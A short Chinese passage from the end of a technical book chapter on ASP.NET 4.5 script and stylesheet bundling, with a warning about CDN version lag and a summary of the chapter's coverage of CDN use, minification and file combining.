![image](img/sq.jpg) **警告** 在项目中使用此类时要小心。它假设 CDN 服务器上存在与本地安装版本匹配的库文件版本。当新版本发布时，CDN 服务器可能需要几天时间才能更新，在此期间，我们的自定义捆绑类将请求一个不存在的 URL。

### 总结

在本章中，我们向你展示了 ASP.NET 4.5 中新增的捆绑功能。捆绑可以使脚本文件和样式表的管理更容易，但它们需要谨慎应用以避免棘手的问题。我们向你展示了如何优化捆绑内容，既通过使用 CDN，也通过压缩和合并。我们简要提到了管理控件所需脚本文件的困难，并通过展示一个同步本地和 CDN 文件版本的标准脚本捆绑的简单增强来结束本章。

